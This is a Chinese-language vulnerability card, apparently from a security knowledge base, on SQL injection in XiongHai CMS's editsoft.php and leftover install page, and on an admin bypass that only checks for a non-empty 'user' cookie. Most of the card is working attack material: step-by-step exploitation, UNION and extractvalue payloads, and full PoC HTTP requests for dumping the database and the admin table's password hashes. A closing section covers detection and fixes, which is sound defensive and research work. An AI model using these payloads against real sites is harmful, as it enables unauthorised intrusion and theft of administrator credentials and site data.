---
id: web-generic-sqli-xhcms-editsoft-install-union-error-injection
title: 熊海CMS editsoft.php 的 id 与安装目录 index.php 的用户名参数直拼 SQL：download 表 18 列联合注入 + extractvalue 报错读库
type: scenario
domain: web
path: web/generic/sqli
technique: xhcms-editsoft-install-concat-sqli
aliases:
- 熊海CMS SQL注入
- editsoft 注入
- install 注入
- download 表联合注入
- xhcms 安装页注入
- checklogin user cookie 绕过
tags:
- sqli
- php
- mysql
- union
- error-based
- cms
- source-audit
- xhcms
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V816
  verified_at: '2026-11-15T12:20:31+08:00'
  notes: 已对照原文核对：editsoft.php 的 id 裸拼单引号上下文、download 表18列联合注入与回显列、install/index.php username 报错注入、checklogin 仅判 cookie 非空；install 注入依赖安装目录残留。dedup_review 成立（既有卡为 login/submit/content/editcolumn 四 sink，本卡为 editsoft/install 新 sink）。
---

## 一句话结论

熊海CMS 除登录/留言/内容/栏目编辑外，`admin/files/editsoft.php` 的 GET `id` 直接拼进 `SELECT * FROM download WHERE id='$id'`（18 列，可联合查询），残留的 `install/index.php` 又把 `$username`/`$password` 拼进 UPDATE 语句（可 extractvalue 报错注入）；后台鉴权 `checklogin.php` 只判断 `$_COOKIE['user']` 非空，任意非空 cookie 即可访问 editsoft。

## 原理

- **editsoft.php**：`require '../inc/checklogin.php'; require '../inc/conn.php'; $id=$_GET['id']; $query = "SELECT * FROM download WHERE id='$id'"; $resul = mysql_query($query) or die('SQL语句有误：'.mysql_error());`。`id` 单引号包裹但无 `addslashes`/`intval`，用 `-1' union select ...` 闭合即注入；`download` 表为 18 列，`order by` 递增确认后即可联合查询。
- **install/index.php**：安装流程的 UPDATE 语句把 `$password`、`$username` 直接拼接（原文代码截图），对用户名提交单引号即报 SQL 语法错误，再用 `extractvalue(1,concat(0x7e,(select database()),0x7e))` 在错误页回显库名；安装目录未删除时无需任何登录。
- **checklogin.php**：`$user=$_COOKIE['user']; if ($user==""){ header("Location: ?r=login"); exit; }`。只检查 Cookie 值是否为空，不校验来源与管理员身份，`Cookie: user=1` 即可进入后台文件（按原文源码；作者未单独演示，但后台注入请求依赖此机制或其先前登录态）。
- **为什么同一 CMS 注入点这么多**：`mysql_query` + 字符串拼接 + `or die(mysql_error())` 是 PHP 5 时代常见写法，每个业务文件各自处理参数，修一处不等于修其他；本卡的 sink（`download` 表查询、安装 UPDATE）与登录/留言/内容/栏目编辑不同，属于不同入口的独立注入点。
- **联合注入回显**：`editsoft` 页面会把 `download` 记录渲染出来，`select` 的第 2 列（database()）与第 10/11 列（user()/@@version）等位置直接显示在页面；具体回显列以实际页面为准，可先用 `-1' union select 1,2,3,...,18--+` 定位。

## 触发条件

- 目标为熊海CMS，`admin/files/editsoft.php` 可访问；后台 Cookie 校验缺陷存在（`user` 非空即可）或已拿到后台会话。
- `install/` 目录在安装完成后未被删除，且安装程序仍可执行 UPDATE 分支。
- MySQL 开启错误回显（`mysql_error()` 未屏蔽）；editsoft 的联合查询需要页面回显至少一列。
- 数据库为 `mysql_*` 扩展可用的 PHP 5.x（现代 PHP 不兼容旧代码）。

## 利用步骤

1. 后台鉴权绕过：直接带 `Cookie: user=1` 访问 `admin/?r=editsoft&type=2&id=1`。
2. 确认注入与列数：`id=1' order by 18--+` 正常、`order by 19--+` 报错；随后 `id=-1' union select 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18--+` 观察回显位。
3. 读库/表/数据：把回显位替换为 `database()`、`user()`、`@@version`；再查 `information_schema.tables/columns`，最后读 `manage` 管理员表（口令哈希可离线破解或用于登录）。
4. 安装页注入：访问 `install/index.php`，在用户名处提交 `1' and (extractvalue(1,concat(0x7e,(select database()),0x7e)))#`，从错误回显中逐字读取库名/表名/管理员凭据。
5. 若安装目录已被删除，用 editsoft 联合注入直接拖库。

## PoC

```http
GET /admin/?r=editsoft&type=2&id=-1%27union%20select%201,database(),3,4,5,6,7,8,9,user(),@@version,12,13,14,15,16,17,18--+ HTTP/1.1
Host: target
Cookie: user=1
```

```http
POST /install/index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

username=1%27%20and%20(extractvalue(1,concat(0x7e,(select%20database()),0x7e)))%23&password=123456&...
```

```text
# 报错回显（示例）
SQL语句有误：XPATH syntax error: '~xhcmcs~'
```

## 变体与关联

- 变体：editsoft 的 `type` 参数与 id 同源可用；若联合查询回显受限，改用 `updatexml/extractvalue` 报错注入或时间盲注。
- 变体：`checklogin.php` 的 cookie 判断可用 `Cookie: user=1` 直接过；若应用改成 `isset($_SESSION['admin'])` 则此绕过失效。
- 关联：[[web-generic-sqli-xhcms-multi-point-updatexml-error-injection]] 覆盖同一 CMS 的登录/留言/内容/栏目编辑四个 sink（本卡不重复）；[[web-generic-sqli-bluecms-adjs-ad-id-union-injection]] 同为老 CMS 联合注入。
- 边界：`display_errors` 关闭、`mysql_*` 扩展移除、参数化改造、install 目录被删（仍可由 editsoft 拖库）会使部分链失效。

## 检测与防御

- 检测：`editsoft` 的 `id` 出现单引号、`union select`、`order by`、注释符；`install/index.php` 的用户名参数出现 `extractvalue(`、`concat(0x7e`；携带 `Cookie: user=` 直接访问后台文件的请求。
- 修复：全部改为 PDO/预处理；`id` 强制 `intval`；安装完成后删除 `install/` 并校验 `install.lock`；错误信息不输出到响应。
- 加固：后台鉴权改为服务端 Session + 角色校验，不能仅凭客户端 Cookie 值；统一错误页；对 `information_schema`/报错函数做 WAF 拦截作为补充。
